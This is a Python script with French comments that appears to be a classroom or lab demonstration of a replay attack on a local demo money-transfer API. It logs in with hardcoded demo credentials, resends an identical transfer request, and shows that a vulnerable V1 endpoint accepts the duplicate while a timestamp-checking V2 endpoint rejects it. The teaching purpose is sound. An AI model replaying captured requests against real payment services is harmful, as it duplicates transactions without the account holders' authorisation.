#!/usr/bin/env python3
"""
Script wrapper pour l'attaque Replay - Automatisé et facile à utiliser

Démontre comment:
1. Capturer une requête légitime
2. Attendre que le timestamp expire
3. Rejouer la requête
4. Démontrer les différences entre V1 (vulnérable) et V2 (sécurisé)
"""

import requests
import json
import time
import subprocess
import sys
from datetime import datetime

BASE_URL = "http://127.0.0.1:8000"

def print_section(title):
    print(f"\n{'='*70}")
    print(f"  {title}")
    print(f"{'='*70}\n")

def login(username, password):
    """Récupérer un token JWT"""
    response = requests.post(
        f"{BASE_URL}/login",
        json={"username": username, "password": password}
    )
    if response.status_code == 200:
        data = response.json()
        print(f"✅ Login réussi: {username}")
        return data.get('token') or data.get('access_token')
    else:
        print(f"❌ Login échoué: {response.text}")
        return None

def test_replay_attack_v1():
    """Test de replay attack sur V1 (vulnérable)"""
    print_section("ATTAQUE REPLAY - VERSION V1 (VULNÉRABLE)")
    
    # 1. Login
    print("1️⃣ Connexion...")
    token = login("marmoha", "hacker123")
    if not token:
        return False
    
    # 2. Effectuer un transfert initial
    print("\n2️⃣ Effectuer un premier transfert...")
    payload = {
        "to_user_id": 1,
        "amount": 50,
        "from_user_id": 3
    }
    
    headers = {
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json"
    }
    
    response = requests.post(
        f"{BASE_URL}/v1/transfer",
        json=payload,
        headers=headers
    )
    
    if response.status_code != 200:
        print(f"❌ Erreur lors du transfert: {response.text}")
        return False
    
    print(f"✅ Transfert effectué: ")
    print(f"   De user 3 à user 1: {payload['amount']} FCFA")
    print(f"   Réponse: {response.json()}")
    
    # 3. Attendre et rejouer
    print("\n3️⃣ Attendre 12 secondes puis rejouer la même requête...")
    print("   (En V1, il n'y a pas de validation de timestamp)")
    
    for i in range(12, 0, -1):
        print(f"   ⏳ Attente... {i}s", end='\r')
        time.sleep(1)
    print("   ✓ Temps écoulé - Rejeu de la requête en cours...     ")
    
    # 4. Rejouer la requête
    response2 = requests.post(
        f"{BASE_URL}/v1/transfer",
        json=payload,
        headers=headers
    )
    
    print(f"\n4️⃣ Résultat du rejeu:")
    if response2.status_code == 200:
        print(f"   🚨 VULNÉRABILITÉ CONFIRMÉE!")
        print(f"   La même requête a été acceptée deux fois!")
        print(f"   Réponse: {response2.json()}")
        return True
    else:
        print(f"   Réponse ({response2.status_code}): {response2.text}")
        return False

def test_replay_attack_v2():
    """Test de replay attack sur V2 (sécurisé)"""
    print_section("ATTAQUE REPLAY - VERSION V2 (SÉCURISÉE)")
    
    # 1. Login
    print("1️⃣ Connexion...")
    token = login("marmoha", "hacker123")
    if not token:
        return False
    
    # 2. Effectuer un transfert initial
    print("\n2️⃣ Effectuer un premier transfert...")
    payload = {
        "to_user_id": 2,
        "amount": 50,
        "from_user_id": 3
    }
    
    headers = {
        "Authorization": f"Bearer {token}",
        "Content-Type": "application/json",
        "X-Timestamp": str(int(time.time() * 1000))  # Timestamp en millisecondes
    }
    
    response = requests.post(
        f"{BASE_URL}/v2/transfer",
        json=payload,
        headers=headers
    )
    
    if response.status_code != 200:
        print(f"❌ Erreur lors du transfert: {response.text}")
        return False
    
    print(f"✅ Transfert effectué: ")
    print(f"   De user 3 à user 2: {payload['amount']} FCFA")
    print(f"   Timestamp: {headers['X-Timestamp']}")
    print(f"   Réponse: {response.json()}")
    
    # 3. Attendre et rejouer
    print("\n3️⃣ Attendre 12 secondes puis rejouer avec le MÊME timestamp...")
    print("   (En V2, le timestamp doit être ≤10s d'âge)")
    
    for i in range(12, 0, -1):
        print(f"   ⏳ Attente... {i}s", end='\r')
        time.sleep(1)
    print("   ✓ Temps écoulé - Rejeu de la requête en cours...     ")
    
    # 4. Rejouer la requête avec le MÊME timestamp (maintenant expiré)
    response2 = requests.post(
        f"{BASE_URL}/v2/transfer",
        json=payload,
        headers=headers
    )
    
    print(f"\n4️⃣ Résultat du rejeu:")
    if response2.status_code == 403:
        print(f"   ✅ PROTECTION CONFIRMÉE!")
        print(f"   La requête avec timestamp expiré a été rejetée!")
        print(f"   Réponse (403): {response2.text}")
        return True
    elif response2.status_code == 400:
        print(f"   ✅ PROTECTION CONFIRMÉE!")
        print(f"   Erreur de validation du timestamp!")
        print(f"   Réponse (400): {response2.text}")
        return True
    else:
        print(f"   ⚠️  Réponse inattendue ({response2.status_code}): {response2.text}")
        return False

def test_replay_comparison():
    """Comparaison V1 vs V2"""
    print_section("COMPARAISON: V1 vs V2")
    
    print("VERSION V1 (VULNÉRABLE):")
    print("-" * 70)
    v1_result = test_replay_attack_v1()
    
    print("\n\nVERSION V2 (SÉCURISÉE):")
    print("-" * 70)
    v2_result = test_replay_attack_v2()
    
    # Résumé
    print_section("RÉSUMÉ")
    print(f"V1 (Vulnérable): {'🚨 ATTAQUE RÉUSSIE' if v1_result else '✅ Échec'}")
    print(f"V2 (Sécurisée):  {'❌ Bloquée' if v2_result else '⚠️  Bloquée mais avec résultat inattendu'}")
    
    if v1_result and v2_result:
        print("\n✅ Démonstration complète réussie!")
        print("   - V1 est vulnérable aux attaques replay")
        print("   - V2 bloque les tentatives de replay avec timestamp expiré")
    
    return v1_result and v2_result

if __name__ == "__main__":
    print("\n" + "="*70)
    print("  DÉMONSTRATION: ATTAQUE REPLAY (Replay Attack)")
    print("="*70)
    print("\nLe Replay Attack consiste à:")
    print("  1. Capturer une requête légitime (ex: transfert d'argent)")
    print("  2. La rejouer ultérieurement pour dupliquer l'action")
    print("  3. Cela peut causer plusieurs transactions non autorisées")
    
    success = test_replay_comparison()
    
    sys.exit(0 if success else 1)
